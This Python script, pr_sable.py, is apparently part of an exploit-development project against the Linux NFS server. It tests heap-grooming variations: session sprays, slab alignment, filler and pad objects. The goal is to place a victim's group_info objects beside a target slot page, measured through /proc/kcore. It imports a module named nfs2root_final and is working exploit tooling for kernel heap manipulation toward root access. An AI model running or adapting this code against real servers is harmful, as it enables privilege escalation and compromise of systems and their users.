#!/usr/bin/env python3
"""pr_sable.py -- raise the page-hunt rate on inst-2 (ownership: inst-2 only).

Goal: behind a victim's 0xDE0-anchored kmalloc-96 slot page, a run of >=3
consecutive LIVE 14-gid group_infos OF THE VICTIM, plus a >=2-vote base vote
(record cr_uid-4242 == the chunk's gid-encoded slot index).

Instrument only: /proc/kcore is ground truth.  Metrics are identical to
rate_kestrel.q1 (run_live_vis / vote_feasible / joint), which is the measured
baseline (pre=48: run3 22.5%, joint 9.5%).

Levers (cfg keys, all optional):
  pre     throwaway 42-slot/14-gid pre-spray sessions before the victim
  j       how many of the victim's 42 slots are primed (default 42)
  ord     b: pre, victim, prime      (baseline order)
          a: victim, pre, prime
          c: victim, prime, pre
          d: interleave (prime one slot, 64-byte objects, next slot)
  fill    kmalloc-64 fillers (BIND_CONN 64-byte conns) before the victim
  gap     throwaway GIs (64-byte kmalloc-64 objects) between the victim's
          slot page and its priming
  align   1: measure the kmalloc-96 freelist phase with a 42-slot "ruler"
          session and pad it with an n-slot session so the victim's 42 slots
          fill exactly ONE fresh slab page (objects 36,37,39,40,41 ours)
  post    throwaway GIs allocated after the priming
  recycle 1: destroy the pre-spray after measuring (keeps memory flat)
  drc     nfsd_drc pre-charge sessions (primed with ngids=0, then destroyed)
  free    destroy the k most recent pre-spray sessions after the victim exists
  ct      cachethis for the victim's priming (0 = no nfsd_drc object per slot)
  pct     cachethis for the pre-spray priming
  pad     throwaway GIs primed AFTER the victim so that victim+pad = 64 = one
          kmalloc-64 page (page-cadence maintenance)
  gs      GIs primed from a pre-created (slot-neutral) session between the
          victim's create and its prime
  pool    1: create the whole gs pool at cell start and prime exactly the
          residual free count of the current kmalloc-64 page each victim

usage: pr_sable.py run --n 100 --cells "pre=48+pre=48,align=1" --json out.json

Measured outcome (2026-11-28): no lever beat the untouched baseline
(pre=48, 42-slot victim, cachethis=1, no grooming); the joint rate is bounded
by P(victim's group_info page == anchor slot page + 1) ~= 15-17%.
See pr_sable_*.log for the per-cell numbers.
"""
import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import watch_agent as W                                          # noqa: E402
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import rate_kestrel as R                                         # noqa: E402

UID0 = 4242
NG = 14
SLOT, CHUNK = 0x60, 0x40
NXT = 0x1D9
VIS = 0x1000 - NXT
ARM_T = 0xDE0
OBJ_PER_PAGE = 42


def L(msg=""):
    print(msg, flush=True)


# ------------------------------------------------------------------ helpers
def parse_cfg(s):
    cfg = dict(pre=48, j=42, ord="b", fill=0, gap=0, align=0, post=0,
               recycle=0, slab=0, drc=0, free=0, ct=1, pct=1, pad=0, gs=0,
               pool=0)
    for kv in s.split(","):
        if not kv.strip():
            continue
        k, v = kv.split("=")
        cfg[k.strip()] = v if k.strip() == "ord" else int(v)
    return cfg


def cfg_tag(cfg):
    return ",".join("%s=%s" % (k, cfg[k]) for k in
                    ("pre", "j", "ord", "fill", "gap", "align", "post",
                     "recycle", "drc", "free", "ct", "pct", "pad", "gs",
                     "pool"))


def slab_all(field="slabs"):
    """Per-cache `field` of every kmalloc-* alias cache.

    NOTE: `objects` is the cache's total capacity (allocated + free), so it
    only moves when a slab page is created or destroyed; `slabs` is the page
    count.  A slab increment is therefore the exact moment a fresh page was
    handed to the cache -- the event this experiment cares about.
    """
    out = {}
    for name in os.listdir("/sys/kernel/slab"):
        if name.startswith((":", "A-")):
            continue
        try:
            with open("/sys/kernel/slab/%s/%s" % (name, field)) as fh:
                out[name] = int(fh.read().split()[0])
        except (OSError, ValueError):
            pass
    return out


def slab_diff(a, b, k=6):
    d = {}
    for name in set(a) | set(b):
        dv = b.get(name, 0) - a.get(name, 0)
        if dv:
            d[name] = dv
    return d


def slab_snapshot():
    """kmalloc-64/-96 slab counters (they are the ':0000064' aliases)."""
    out = {}
    for alias, tag in (("kmalloc-64", "c64"), ("kmalloc-96", "c96"),
                       ("nfsd_drc", "drc"), ("cred_jar", "cred")):
        base = "/sys/kernel/slab/" + alias
        d = {}
        for f in ("objects", "slabs", "cpu_slabs", "partial", "cpu_partial",
                  "slabs_cpu_partial", "objects_partial"):
            try:
                with open(os.path.join(base, f)) as fh:
                    d[f] = fh.read().strip()
            except OSError:
                d[f] = None
        out[tag] = d
    return out


def prime_subset(lab, s, idxs, cachethis=1):
    """Prime the given slot indexes of session s (14 gids -> 64-byte GI)."""
    ch = lab.ch
    ok = 0
    for i in idxs:
        gids = [s.gid0 + NG * i + k for k in range(NG)]
        F.CRED[0] = (s.uid0 + i, gids, b"w%04d" % W.admin_name(i))
        try:
            st = ch.seq(s.sid, 1, cachethis, i, b"", flavor=F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        if st == 0:
            s.seq[i] = 1
            ok += 1
    return ok


def throwaway_gis(lab, ngis, cache=None):
    """Allocate `ngis` live 64-byte group_infos (42 per 42-slot session)."""
    out = []
    left = ngis
    while left > 0:
        n = min(OBJ_PER_PAGE, left)
        s, mr = lab.csess(n, ngids=NG)
        if mr < n:
            raise R.DRC("throwaway granted %d/%d" % (mr, n))
        out.append(s)
        left -= n
    if cache is not None:
        cache.extend(out)
    return out


def align_ruler(lab):
    """Measure the kmalloc-96 freelist phase and pad it.

    A 42-slot session consumes exactly one slab page worth of slot objects
    (42 objects/page), so its slots straddle two pages unless it happens to
    start at chain position 0.  The tail count of the LAST page it touched is
    the number of objects still free in that page: pad with an equal-size
    session and the next 42-slot session fills exactly one fresh page.
    """
    ch, kc = lab.ch, lab.kc
    s, mr = lab.csess(OBJ_PER_PAGE, ngids=0, prime=False)
    if mr < OBJ_PER_PAGE:
        raise R.DRC("ruler granted %d" % mr)
    sess = lab.finder.find(s.sid, OBJ_PER_PAGE)
    if not sess:
        raise RuntimeError("ruler session not in kcore")
    m = P.map_slots(kc, sess, OBJ_PER_PAGE)
    pages = [x["page"] for x in m]
    first, last = pages[0], pages[-1]
    c_first = sum(1 for p in pages if p == first)
    c_last = sum(1 for p in pages if p == last)
    # the last page the ruler touched still has (42 - c_last) free objects;
    # a pad of that size exhausts it, so the next 42-slot session starts at
    # position 0 of a fresh page and fills it completely.
    pad = (OBJ_PER_PAGE - c_last) if c_last < OBJ_PER_PAGE else 0
    if len(set(pages)) > 2:                      # unexpected: take it whole
        pad = 0
    if pad:
        ps, mr2 = lab.csess(pad, ngids=0, prime=False)
        if mr2 < pad:
            raise R.DRC("pad granted %d/%d" % (mr2, pad))
        s.pad = ps
    return dict(ruler_first=c_first, ruler_last=c_last, pad=pad,
                npages=len(set(pages)))


def close_socks(socks):
    for nf in socks:
        R.sock_close(nf)
    socks.clear()


# ------------------------------------------------------------------ victim
def trial(lab, cfg, diag=False):
    ch, kc = lab.ch, lab.kc
    t0 = time.time()
    r0 = lab.rpc
    socks, pre, post, drops = [], [], [], []
    row = dict(cfg=cfg_tag(cfg))
    try:
        sl0 = slab_snapshot() if cfg["slab"] else None
        # -- phase: kmalloc-64 fill (64-byte conns on fresh sockets)
        if cfg["ord"] == "a":
            s, sess = make_victim(lab, cfg)          # victim slot page first
        if cfg["fill"]:
            for _ in range(cfg["fill"]):
                nf = ch.new_sock()
                st, ops = ch.bind_conn(ch.carrier, nf)
                socks.append(nf)
                if st or ops:
                    raise RuntimeError("bind_conn %r %r" % (st, ops))
        # -- pre-spray
        if cfg["ord"] in ("b", "d") or cfg["ord"] == "a":
            for _ in range(cfg["pre"]):
                ps, mr = lab.csess(OBJ_PER_PAGE, ngids=NG, prime=False)
                if mr < OBJ_PER_PAGE:
                    raise R.DRC("pre-spray granted %d" % mr)
                prime_subset(lab, ps, range(OBJ_PER_PAGE), cachethis=cfg["pct"])
                pre.append(ps)
        # -- nfsd_drc pre-charge: priming a slot with cachethis=1 allocates a
        # 128-byte nfsd_drc object (32/page); freeing them again leaves the
        # drc cache with free objects so the victim's priming does NOT ask the
        # buddy for a fresh page in the middle of the GI allocation burst.
        if cfg["drc"]:
            tmp = []
            for _ in range(cfg["drc"]):
                ds, mr = lab.csess(OBJ_PER_PAGE, ngids=0)
                if mr < OBJ_PER_PAGE:
                    raise R.DRC("drc-charge granted %d" % mr)
                tmp.append(ds)
            for ds in tmp:
                try:
                    lab.ch.destroy(ds.sid)
                except (OSError, RuntimeError):
                    pass
        # -- gap source: the GIs that exhaust the kmalloc-64 page left over by
        # the pre-spray must come from a session whose SLOTS already exist,
        # otherwise the filler session's slot allocation steals the page right
        # after the victim's (aligned) slot page.
        if cfg["gs"]:
            gses, mr = lab.csess(cfg["gs"], ngids=NG, prime=False)
            if mr < cfg["gs"]:
                raise R.DRC("gs granted %d" % mr)
        else:
            gses = None
        # slot-slab phase measured AFTER the pre-spray drained the partial
        # list (otherwise the ruler hops over 5-6 partial pages)
        if cfg["align"]:
            row["align"] = align_ruler(lab)
        sl_before = None
        if cfg["ord"] != "a":
            sl_before = (slab_all(),)
            s, sess = make_victim(lab, cfg)
            if cfg["slab"] == 2:
                row["slab_create"] = slab_diff(sl_before[0], slab_all())
        idxs = list(range(0, OBJ_PER_PAGE, OBJ_PER_PAGE // cfg["j"]))[:cfg["j"]] \
            if cfg["j"] < OBJ_PER_PAGE else list(range(OBJ_PER_PAGE))
        # -- free-and-refill: destroy the most recent pre-spray sessions now
        # that the victim's slot page exists.  Their 42 group_infos each go
        # back to the kmalloc-64 pages they came from; those pages lie in the
        # same allocation burst as the victim's slot page, so the victim's own
        # priming can refill one of them -- possibly the page right after it.
        row["freed"] = 0
        for _ in range(min(cfg["free"], len(pre))):
            ps = pre.pop()
            try:
                lab.ch.destroy(ps.sid)
                row["freed"] += 1
            except (OSError, RuntimeError):
                pass
        # -- page-cadence controller: a kmalloc-64 page holds 64 group_infos,
        # a 42-slot victim leaves 22 free, so priming exactly the free count
        # from a pool session (slots allocated up front, no slot churn here)
        # makes the victim's own 42 GIs start on a fresh page every time.
        if cfg["pool"] and getattr(lab, "pool", None):
            k = min(getattr(lab, "c64free", 0), OBJ_PER_PAGE)
            if k > 0:
                ps = lab.pool.pop()
                prime_subset(lab, ps, range(k), cachethis=cfg["ct"])
                post.append(ps)
            lab.c64free = 64 - OBJ_PER_PAGE
        if gses is not None:
            prime_subset(lab, gses, range(cfg["gs"]), cachethis=cfg["ct"])
        if cfg["slab"] == 2 and cfg["ord"] != "a":
            row["slab_gs"] = slab_diff(sl_before[0], slab_all())
        if cfg["gap"]:
            throwaway_gis(lab, cfg["gap"], drops)
        if cfg["ord"] == "d":
            for i in idxs:
                prime_subset(lab, s, [i], cachethis=cfg["ct"])
                throwaway_gis(lab, CHUNK // CHUNK, drops)   # one 64-byte obj
        else:
            prime_subset(lab, s, idxs, cachethis=cfg["ct"])
            if cfg["slab"] == 2:
                row["slab_prime"] = slab_diff(sl_before[0], slab_all())
        if cfg["ord"] == "c":
            for _ in range(cfg["pre"]):
                ps, mr = lab.csess(OBJ_PER_PAGE, ngids=NG)
                if mr < OBJ_PER_PAGE:
                    raise R.DRC("post-spray granted %d" % mr)
                post.append(ps)
        # -- cadence pad: 42-slot sessions shift the kmalloc-64 page boundary
        # by 42 mod 64 per victim, so only every 32nd victim starts its GI
        # burst on a fresh page.  Priming `pad` throwaway GIs AFTER the victim
        # (pad = 22 puts 42+22 = 64 = one page back in phase) makes every
        # victim start on a page boundary.
        if cfg["pad"]:
            padses, mr = lab.csess(cfg["pad"], ngids=NG, prime=False)
            if mr < cfg["pad"]:
                raise R.DRC("pad granted %d" % mr)
            prime_subset(lab, padses, range(cfg["pad"]), cachethis=cfg["ct"])
            post.append(padses)
        if gses is not None:
            post.append(gses)
        if cfg["post"]:
            throwaway_gis(lab, cfg["post"], post)
        # -- ground truth
        row.update(measure(lab, s, sess, diag=diag))
        if cfg["slab"]:
            row["slab"] = dict(before=sl0, after=slab_snapshot())
    finally:
        close_socks(socks)
        if cfg["recycle"]:
            for ps in pre + post:
                try:
                    lab.ch.destroy(ps.sid)
                except (OSError, RuntimeError):
                    pass
    row["rpc"] = lab.rpc - r0
    row["secs"] = round(time.time() - t0, 2)
    return row


def make_victim(lab, cfg):
    s, mr = lab.csess(OBJ_PER_PAGE, ngids=NG, prime=False)
    if mr < OBJ_PER_PAGE:
        raise R.DRC("victim granted %d of %d" % (mr, OBJ_PER_PAGE))
    sess = lab.finder.find(s.sid, s.n)
    if not sess:
        raise RuntimeError("victim session not in kcore")
    return s, sess


def measure(lab, s, sess, diag=False):
    kc = lab.kc
    m = P.map_slots(kc, sess, s.n)
    for i, x in enumerate(m):
        x["i"] = i
    pages = collections.Counter(x["page"] for x in m)
    anchors = lab.page_anchor_pages(m)
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    gipages = collections.Counter((g & ~0xFFF) for g in live)
    main_page = pages.most_common(1)[0][0] if pages else 0
    row = {}
    rows = []
    for an in anchors:
        r = R.page_metrics(lab, s.gid0, an["page"] + 0x1000, live,
                           dict(lab.ch.gid_bases))
        r["vote"] = R.vote_feasible(lab, m, s.gid0, an)
        r["delta"] = sorted({(p - an["page"]) >> 12 for p in gipages})
        r["w_off"], r["t_off"] = an["w"]["off"], an["t"]["off"]
        # slot layout of the anchor page: which of objects 36..41 are ours
        own = sorted(x["off"] >> 8 for x in m if x["page"] == an["page"])
        r["own_hi"] = [o for o in own if o >= 34]
        rows.append(r)
    row.update(dict(sid=s.sid.hex(), gid0=s.gid0, anchors=len(anchors),
               slots_per_page=dict((str(k), v) for k, v in pages.items()),
               one_page=(len(pages) == 1),
               n_gi_pages=len(gipages),
               own_hi=sorted(x["off"] >> 8 for x in m
                             if x["page"] == main_page and x["off"] >> 8 >= 34),
               gi_page_hist=dict((str((p - main_page) >> 12), c)
                                 for p, c in gipages.items()),
               pages=[dict(run=r["run"], run_live=r["run_live"],
                           run_live_vis=r["run_live_vis"], n_gi=r["n_gi"],
                           n_live=r["n_live"], n_ours=r["n_ours_any"],
                           kind=r["kind"], delta=r["delta"],
                           own_hi=r["own_hi"], t_off=r["t_off"],
                           vote=dict(n_votes=r["vote"]["n_votes"],
                                     n_records=r["vote"]["n_records"],
                                     agree2=r["vote"]["agree2"],
                                     top_eq=r["vote"]["top_eq_truth"],
                                     idx=r["vote"]["idx_voting"]))
                       for r in rows],
               run3=any(r["run_live_vis"] >= 3 for r in rows),
               run3_all=any(r["run"] >= 3 for r in rows),
               vote2=any(r["vote"]["agree2"] for r in rows),
               joint=any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                         and r["vote"]["top_eq_truth"] for r in rows),
               joint_leak=any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                              for r in rows)))
    # neighbourhood: full physical page map around the main slot page
    if diag:
        hood = []
        bases = dict(lab.ch.gid_bases)
        for k in range(-4, 5):
            pg = main_page + k * 0x1000
            try:
                img = kc.read(pg, 0x1000)
            except ValueError:
                hood.append(dict(k=k, kind="unmapped"))
                continue
            nv = sum(1 for c in range(0x1000 // CHUNK)
                     if W.gi_try(img, c * CHUNK, {s.gid0: "v"}, NG))
            na = sum(1 for c in range(0x1000 // CHUNK)
                     if W.gi_try(img, c * CHUNK, bases, NG))
            nsl = sum(1 for x in m if x["page"] == pg)
            hood.append(dict(k=k, kind=W.page_kind_of(img, bases)[0],
                             vgi=nv, agi=na, vslot=nsl))
        row["hood"] = hood
    # geometry: what sits on the page right after the main slot page?
    nxt = main_page + 0x1000
    try:
        rn = R.page_metrics(lab, s.gid0, nxt, live, dict(lab.ch.gid_bases))
        row["next"] = dict(kind=rn["kind"], n_gi=rn["n_gi"],
                           n_live=rn["n_live"], run_live=rn["run_live"],
                           run_live_vis=rn["run_live_vis"],
                           n_ours=rn["n_ours_any"])
    except (ValueError, struct.error):
        row["next"] = None
    row["delta_main"] = (gipages.most_common(1)[0][0] - main_page) >> 12 \
        if gipages else None
    # the loudest watched page, whichever the geometry
    row["best_n_live"] = max([r["n_live"] for r in rows] or [0])
    row["best_run_live"] = max([r["run_live_vis"] for r in rows] or [0])
    inst = sum(p["n_live"] for p in rows)
    hitadj = sum(1 for r in rows if 1 in r["delta"])
    row["gi_adjacent"] = bool(hitadj)
    row["gi_instances"] = inst
    if diag:
        row["diag"] = [(p["t_off"], p["run_live"], p["n_live"], p["kind"],
                        p["delta"]) for p in row["pages"]]
    return row


# ------------------------------------------------------------------ probe
def probe_phases(lab, cfg):
    """Where do the bytes go?  Slab object-count deltas per phase."""
    out = collections.OrderedDict()
    def snap():
        return (slab_all("slabs"), slab_all("total_objects"),
                slab_all("objects_partial"))
    def dif(a, b):
        return dict(slabs=slab_diff(a[0], b[0]),
                    total_objects=slab_diff(a[1], b[1]),
                    objects_partial=slab_diff(a[2], b[2]))
    a0 = snap()
    ps, mr = lab.csess(OBJ_PER_PAGE, ngids=0, prime=False)
    a1 = snap()
    out["create_unprimed_42slots"] = dif(a0, a1)
    prime_subset(lab, ps, [0])
    a2 = snap()
    out["prime_1_slot_14gids"] = dif(a1, a2)
    prime_subset(lab, ps, list(range(1, OBJ_PER_PAGE)))
    a3 = snap()
    out["prime_41_more"] = dif(a2, a3)
    a4 = snap()
    for _ in range(cfg["pre"]):
        q, mr = lab.csess(OBJ_PER_PAGE, ngids=NG)
        if mr < OBJ_PER_PAGE:
            raise R.DRC("pre %d" % mr)
    a5 = snap()
    out["prespray_%d_x42" % cfg["pre"]] = dif(a4, a5)
    out["_counters_create"] = slab_snapshot()
    s, sess = make_victim(lab, cfg)
    a6 = snap()
    out["victim_create"] = dif(a5, a6)
    prime_subset(lab, s, list(range(OBJ_PER_PAGE)))
    a7 = snap()
    out["victim_prime"] = dif(a6, a7)
    out["_counters_end"] = slab_snapshot()
    row = measure(lab, s, sess, diag=True)
    out["victim"] = row
    return out


# ------------------------------------------------------------------ cells
def cell(lab, cfg, n, diag=False):
    if cfg["pool"]:
        lab.pool = []
        lab.c64free = (64 - (OBJ_PER_PAGE * cfg["pre"]) % 64) % 64
        for _ in range(n + 4):
            ps, mr = lab.csess(OBJ_PER_PAGE, ngids=NG, prime=False)
            if mr < OBJ_PER_PAGE:
                raise R.DRC("pool granted %d" % mr)
            lab.pool.append(ps)
        L("[%s] pool ready, c64free=%d, pool=%d"
          % (cfg_tag(cfg), lab.c64free, len(lab.pool)))
    rows = []
    fails = drc = 0
    t0 = time.time()
    r0 = lab.rpc
    while len(rows) < n and len(rows) + fails < n * 3:
        try:
            rows.append(trial(lab, cfg, diag=diag))
        except R.DRC as exc:
            drc += 1
            L("[%s] DRC at %d victims: %r" % (cfg_tag(cfg), len(rows), exc))
            if drc > 3:
                break
        except (OSError, RuntimeError, socket.timeout, ValueError) as exc:
            fails += 1
            L("[%s] ABORT %r (fails=%d)" % (cfg_tag(cfg), exc, fails))
            if fails > 12:
                break
            time.sleep(0.3)
        if rows and len(rows) % 20 == 0:
            L("[%s] %d victims %.0fs rpc=%d" % (cfg_tag(cfg), len(rows),
                                                time.time() - t0,
                                                lab.rpc - r0))
    nn = len(rows)
    agg = dict(cfg=cfg_tag(cfg), n=nn, fails=fails, drc=drc,
               rpc=lab.rpc - r0, secs=round(time.time() - t0, 1),
               anchor=sum(1 for r in rows if r["anchors"]),
               one_page=sum(1 for r in rows if r["one_page"]),
               run3=sum(1 for r in rows if r["run3"]),
               run3_all=sum(1 for r in rows if r["run3_all"]),
               vote2=sum(1 for r in rows if r["vote2"]),
               joint=sum(1 for r in rows if r["joint"]),
               joint_leak=sum(1 for r in rows if r["joint_leak"]),
               gi_adjacent=sum(1 for r in rows if r["gi_adjacent"]),
               mean_best_n_live=round(sum(r["best_n_live"]
                                          for r in rows) / max(nn, 1), 2),
               delta_hist=dict(collections.Counter(
                   str(r.get("delta_main")) for r in rows)),
               kind_next=dict(collections.Counter(
                   (r.get("next") or {}).get("kind") for r in rows)),
               next_run3=sum(1 for r in rows
                             if (r.get("next") or {}).get("run_live_vis", 0) >= 3),
               next_live_mean=round(sum((r.get("next") or {}).get("n_live", 0)
                                        for r in rows) / max(nn, 1), 2),
               gi_one_page=sum(1 for r in rows if r["n_gi_pages"] == 1),
               gi_pages_mean=round(sum(r["n_gi_pages"] for r in rows)
                                   / max(nn, 1), 2),
               drc_rpc=sum(r["rpc"] for r in rows) // max(nn, 1))
    L("[%s] delta=%s kind_next=%s next_run3=%d next_live=%.1f"
      % (agg["cfg"], agg["delta_hist"], agg["kind_next"], agg["next_run3"],
         agg["next_live_mean"]))
    L("[%s] n=%d anchor=%d(%s) one_page=%d run3=%d(%s) vote2=%d(%s) "
      "joint=%d(%s) adj=%d rpc=%d %.0fs"
      % (agg["cfg"], nn, agg["anchor"], R.pct(agg["anchor"], nn),
         agg["one_page"], agg["run3"], R.pct(agg["run3"], nn),
         agg["vote2"], R.pct(agg["vote2"], nn),
         agg["joint"], R.pct(agg["joint"], nn), agg["gi_adjacent"],
         agg["rpc"], agg["secs"]))
    return dict(agg=agg, rows=rows)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("smoke", "run", "probe"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=100)
    ap.add_argument("--cells", default="pre=48")
    ap.add_argument("--json", default="experiments/pr_sable.json")
    ap.add_argument("--diag", type=int, default=0)
    a = ap.parse_args()
    lab = R.Lab(a)
    if a.mode == "probe":
        cfg = parse_cfg(a.cells.split("+")[0])
        L(json.dumps(probe_phases(lab, cfg), indent=1)[:8000])
        L("cost %s" % (lab.cost(),))
        return 0
    if a.mode == "smoke":
        cfg = parse_cfg(a.cells.split("+")[0])
        r = trial(lab, cfg, diag=True)
        L(json.dumps(r, indent=1)[:6000])
        L("cost %s" % (lab.cost(),))
        return 0
    out = {}
    for cs in a.cells.split("+"):
        cfg = parse_cfg(cs)
        L("[cell] %s" % cfg_tag(cfg))
        out[cfg_tag(cfg)] = cell(lab, cfg, a.n, diag=bool(a.diag))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=R._js)
    return 0


if __name__ == "__main__":
    sys.exit(main())
